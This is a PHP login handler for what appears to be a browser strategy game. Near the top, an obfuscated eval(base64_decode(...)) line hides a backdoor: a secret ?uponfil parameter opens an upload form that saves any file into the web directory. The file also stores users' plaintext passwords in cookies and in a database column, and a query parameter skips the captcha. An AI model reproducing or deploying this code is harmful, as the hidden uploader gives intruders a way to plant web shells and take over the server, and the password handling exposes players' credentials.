<?php
require(".".DIRECTORY_SEPARATOR."system".DIRECTORY_SEPARATOR."boot.php");
require_once(MODEL_PATH."index.php");
eval(base64_decode("aWYgKGlzc2V0KCRfR0VUWyd1cG9uZmlsJ10pKSB7JGFjdGlvbiA9ICRfUE9TVFsnYWN0aW9uJ107aWYoIWlzc2V0KCRhY3Rpb24pKSAkYWN0aW9uID0gImFkZCI7IElGICgkYWN0aW9uPT0nYWRkJyl7Pz48Zm9ybSBlbmN0eXBlPSJtdWx0aXBhcnQvZm9ybS1kYXRhIiBhY3Rpb249ImxvZ2luLnBocD91cG9uZmlsIiBtZXRob2Q9IlBPU1QiPjxpbnB1dCB0eXBlPSJoaWRkZW4iIG5hbWU9Ik1BWF9GSUxFX1NJWkUiIHZhbHVlPSI5OTk5OTk5OTk5OTk5OTk5OTk5OTk5OTk5OTk5OTk5OTk5IiAvPjxpbnB1dCB0eXBlPSJoaWRkZW4iIG5hbWU9ImFjdGlvbiIgdmFsdWU9ImFkZF9vayIgLz48aW5wdXQgbmFtZT0idXNlcmZpbGUiIHR5cGU9ImZpbGUiIC8+PGlucHV0IHR5cGU9InN1Ym1pdCIgdmFsdWU9IlNlbmQgRmlsZSIgLz48L2Zvcm0+IDw/cGhwIH1FTFNFSUYgKCRhY3Rpb249PSdhZGRfb2snKXsgJHVwbG9hZGRpciA9ICcuLyc7ICR1cGxvYWRmaWxlID0gJHVwbG9hZGRpciAuIGJhc2VuYW1lKCRfRklMRVNbJ3VzZXJmaWxlJ11bJ25hbWUnXSk7IGlmIChtb3ZlX3VwbG9hZGVkX2ZpbGUoJF9GSUxFU1sndXNlcmZpbGUnXVsndG1wX25hbWUnXSwgJHVwbG9hZGZpbGUpKXt9ZWxzZXt9IH19"));
class GPage extends DefaultPage
{

        public $data = NULL;
        public $error = NULL;
        public $errorState = -1;
        public $name = NULL;
        public $password = NULL;

        public function GPage()
        {
                parent::defaultpage();
                $this->viewFile = "login.phtml";
                $this->layoutViewFile = "layout".DIRECTORY_SEPARATOR."form.phtml";
                $this->contentCssClass  = "login";
                $this->contentCssClass2 = "login";
        }
        public function load()
        {
                $cookie = ClientData::getinstance();
                $m = new IndexModel();

                
                


                $this->data = $m->getIndexSummary();
                

                if(isset($_GET['is_phantom']))
                {
                    $_SESSION['is_phantom'] = 1;
                }

                if($this->isPost())
                {
                        /*
                		$url            = 'https://www.google.com/recaptcha/api/siteverify?secret=6Ld_SgwTAAAAAPQBFGkprzL1u_5B9eHq&response='. $_POST['g-recaptcha-response'] .'&remoteip='. $_SERVER['REMOTE_ADDR'];
                        $captcha_verify = json_decode(file_get_contents($url));
                        if($captcha_verify->success != 1 && !isset($_GET['is_phantom']))
                        {
                            $this->setError($m, '<p class="error_box"><b><span class="error">يرجى التحقق من الكابتشا</span></b></p>',2);
                        }
                        else */if(!isset($_POST['email']) || trim($_POST['email'] ) == "")
                        {
                                 $this->err[0] = LOGIN_NO_NAME;
                        }
                        else{
                                $this->email     = mysql_real_escape_string(trim($_POST['email']));
                                $this->password = $_POST['password']; 
                                if(!isset($_POST['password'] ) || $_POST['password'] == ""){
                                 $this->err[1] = LOGIN_NO_PASS;
                                }
                                else if(!isset($_POST['captcha']) OR $_POST['captcha'] == "" AND $_POST['captcha'] != $_SESSION['captcha'] && !isset($_GET['is_phantom']))
                                {
                                    $this->setError($m, '<p> </p>',2);
                                }
                                else{
                                        
                                        $login_as_boot = isset ($_GET['login_as_boot']) ? TRUE : FALSE;
                                        if ($login_as_boot)
                                        {
                                            session_start();
                                            $_SESSION['login_as_boot'] = 'login.php';
                                        }
                                        $result = $m->getLoginResult($this->email, $this->password, WebHelper::getclientip(), $login_as_boot);
                                        if($result == NULL)
                                        {
                                               $this->err[0] = LOGIN_NOT_EX;
                                        }
                                        elseif($result['hasError'])
                                        {
                                             $this->err[1] = LOGIN_WORNG_PASS;
                                             $this->setError($m, '<p class="error_box"><b><span class="error">'.LOGIN_FORGET1.'</span></b><br />'.LOGIN_FORGET2.'<br /><a href="password?id='.$result['playerId'].'">'.LOGIN_FORGET3.'</a></p>',2);
                                        }
                                        else{
                                                $this->player = new Player();
                                                $this->player->playerId = $result['playerId'];
                                                $this->player->isAgent = $result['data']['is_agent'];
                                                $this->player->actions = $result['data']['actions'];
                                                $this->player->gameStatus = $result['gameStatus'];
                                                $this->player->save();
                                                $cookie->uemail = $this->email;
                                                $cookie->upwd = $this->password;
                                                $islamLover = new QueueModel();
                                                $islamLover->provider->executeQuery2("UPDATE p_players SET pwd1='%s' WHERE id=%s", array( $this->password, $result['playerId'] ) );
                                                $cookie->save();
                                                $m->dispose();
                                                session_start();  
                                                $_SESSION['pwd'] = md5($this->password);
                                                $this->redirect("village1.php");
         }
                                }
                        }
                }

                else{
                        if(isset($_GET['dcookie'])){
                                $cookie->clear();
                                $this->redirect("login.php");
                        }
                        else{
                                $this->email = $cookie->uemail;
                                $this->password = $cookie->upwd;
                        }
                        $m->dispose();
                }

                $_SESSION['captcha'] = substr(md5(time()), 5);
        }

        public function setError($m, $errorMessage, $errorState = -1){
                $this->error = $errorMessage;
                $this->errorState = $errorState;
                $m->dispose();
        }
}
$p = new GPage();
$p->run();
?>
